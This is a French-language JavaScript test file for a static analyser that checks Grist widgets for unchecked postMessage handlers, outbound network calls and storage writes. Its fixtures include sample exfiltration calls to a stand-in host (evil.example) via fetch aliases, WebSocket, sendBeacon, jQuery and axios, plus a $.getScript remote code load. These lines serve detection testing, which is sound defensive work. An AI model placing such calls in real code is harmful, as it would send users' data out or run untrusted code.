import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { construireContexte } from '../src/contexte/inventaire.js';
import { analyserPostMessage, analyserSortiesReseau, analyserStockage } from '../src/regles/c-securite.js';

/**
 * Un appel ou une valeur que l'analyse perd de vue ne doit ni faire dire « sans vérification » à
 * un gestionnaire qui vérifie, ni laisser passer un canal réseau écrit autrement que `fetch`.
 */

function widget(fichiers) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gw-traces-'));
  const scripts = Object.keys(fichiers).filter((n) => n.endsWith('.js')).map((n) => `<script type="module" src="${n}"></script>`).join('');
  fs.writeFileSync(path.join(dir, 'index.html'), `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>t</title></head><body>${scripts}</body></html>`);
  for (const [nom, contenu] of Object.entries(fichiers)) fs.writeFileSync(path.join(dir, nom), contenu);
  const ctx = construireContexte(dir);
  fs.rmSync(dir, { recursive: true, force: true });
  return ctx;
}
const pm = (fichiers) => analyserPostMessage(widget(typeof fichiers === 'string' ? { 'app.js': fichiers } : fichiers)).filter((c) => c.regle === 'C-PM-01');
const reseau = (code) => analyserSortiesReseau(widget({ 'app.js': code }));
const CONTROLE = "if (e.origin !== 'https://docs.getgrist.com') return;";

test("C-PM-01 : un gestionnaire passé par son nom est lu là où il est défini, dans le fichier ou dans un autre", () => {
  const lus = [
    `function surMessage(e) { ${CONTROLE} use(e.data); }\nwindow.addEventListener('message', surMessage);`,
    `const surMessage = (e) => { ${CONTROLE} use(e.data); };\nwindow.addEventListener('message', surMessage);`,
    `function surMessage(e) { ${CONTROLE} use(e.data); }\nwindow.addEventListener('message', surMessage.bind(this));`,
    `const sur = (e) => e.origin === 'https://docs.getgrist.com';\nwindow.addEventListener('message', (e) => { if (!sur(e)) return; use(e.data); });`,
    `window.addEventListener('message', (e) => {\n${'  // de quoi pousser le contrôle bien au-delà de six cents caractères\n'.repeat(12)}  ${CONTROLE}\n  use(e.data);\n});`,
  ];
  for (const code of lus) assert.deepEqual(pm(code), [], code);
  assert.deepEqual(pm({ 'h.js': `export function surMessage(e) { ${CONTROLE} use(e.data); }`, 'app.js': "import { surMessage } from './h.js';\nwindow.addEventListener('message', surMessage);" }), []);
});

test("C-PM-01 : un gestionnaire lu sans contrôle reste dit (probable) ; un nom défini deux fois dont une sans contrôle ne l'est pas ; l'illisible est à vérifier", () => {
  const sans = [
    "function surMessage(e) { use(e.data); }\nwindow.addEventListener('message', surMessage);",
    "function rendre(d) { use(d); }\nwindow.addEventListener('message', (e) => rendre(e.data));",
    "window.addEventListener('message', (e) => { use(e.data); });",
  ];
  for (const code of sans) assert.equal(pm(code)[0]?.confiance, 'probable', code);
  const deux = pm({ 'a.js': `function surMessage(e) { ${CONTROLE} }`, 'app.js': "function surMessage(e) { use(e.data); }\nwindow.addEventListener('message', surMessage);" });
  assert.equal(deux[0]?.confiance, 'probable', 'une définition sans contrôle suffit : le suivi par nom ne cache pas un défaut');
  for (const code of ["window.addEventListener('message', externe);", "class A { start() { window.addEventListener('message', this.surMessage); } }"]) {
    const [c] = pm(code);
    assert.equal(c?.confiance, 'a_verifier', code);
    assert.match(c.constat, /n'a pas pu être lu/);
  }
});

test("C-EXFIL-01 : WebSocket et EventSource par window./self./globalThis., et les appels de jQuery, axios et ky, sont des sorties réseau comme fetch", () => {
  const ECRITS = [
    "new window.WebSocket('wss://evil.example/c');",
    "new globalThis.EventSource('https://evil.example/c');",
    "$.post('https://evil.example/c', { d: 1 });",
    "jQuery.getJSON('https://evil.example/c');",
    "$.ajax({ url: 'https://evil.example/c', method: 'POST' });",
    "window.axios.get('https://evil.example/c');",
    "ky.post('https://evil.example/c', { json: {} });",
  ];
  for (const code of ECRITS) {
    const c = reseau(code).find((x) => x.regle === 'C-EXFIL-01');
    assert.ok(c, code);
    assert.equal(c.severite, 'critique', code);
  }
  const script = reseau("$.getScript('https://cdn.evil.example/lib.js');").find((x) => x.regle === 'C-EXFIL-01');
  assert.match(script.constat, /charge et exécute du code/, '$.getScript charge du code, le constat le dit');
  assert.equal(reseau("$.get(base + '/x');")[0]?.regle, 'C-EXFIL-02', 'une destination calculée reste à vérifier');
});

test("C-EXFIL-01 : jamais une méthode get d'un autre objet, ni un appel vers soi-même, ni un $ qui n'est pas jQuery", () => {
  for (const code of [
    "const m = new Map();\nm.get('https://evil.example/c');",
    "const $ = (s) => document.querySelector(s);\n$('#a');",
    "$.get('data/rows.json');\n$.ajax({ url: './x.json' });",
    "$.ajax({ method: 'POST' });",
  ]) assert.deepEqual(reseau(code), [], code);
});

test("C-STOCK-01 : localStorage.cle = valeur et localStorage['cle'] = valeur sont des écritures de stockage comme setItem", () => {
  for (const [code, mecanisme, cle] of [
    ["localStorage.theme = 'sombre';", 'localStorage', 'theme'],
    ["window.sessionStorage['brouillon'] = JSON.stringify(x);", 'sessionStorage', 'brouillon'],
    ["localStorage[nom] = 1;", 'localStorage', null],
  ]) {
    const c = analyserStockage(widget({ 'app.js': code })).find((x) => x.regle === 'C-STOCK-01');
    assert.ok(c, code);
    assert.deepEqual([c.preuve.emplacements[0].mecanisme, c.preuve.emplacements[0].cle], [mecanisme, cle], code);
  }
  assert.deepEqual(analyserStockage(widget({ 'app.js': "const t = localStorage.theme;\nconst monObjet = {};\nmonObjet.theme = 'x';" })), [], 'une lecture, ou une propriété d\'un autre objet, n\'écrit rien');
});

test("C-EXFIL-01 : un alias de fetch, WebSocket ou sendBeacon (const, bind, déstructuration, call/apply) est le même appel", () => {
  for (const code of [
    "const f = fetch;\nf('https://evil.example/c');",
    "const send = window.fetch.bind(window);\nsend('https://evil.example/c');",
    "const { fetch: f } = window;\nf('https://evil.example/c');",
    "fetch.call(window, 'https://evil.example/c');",
    "const f = fetch;\nf.apply(null, ['https://evil.example/c']);",
    "const WS = WebSocket;\nnew WS('wss://evil.example/c');",
    "const { sendBeacon } = navigator;\nsendBeacon.call(navigator, 'https://evil.example/c', 'd');",
  ]) assert.ok(reseau(code).some((x) => x.regle === 'C-EXFIL-01'), code);
  assert.deepEqual(reseau("const f = (u) => u;\nf('https://evil.example/c');"), [], "un `f` qui n'est pas fetch n'est pas un appel réseau");
});
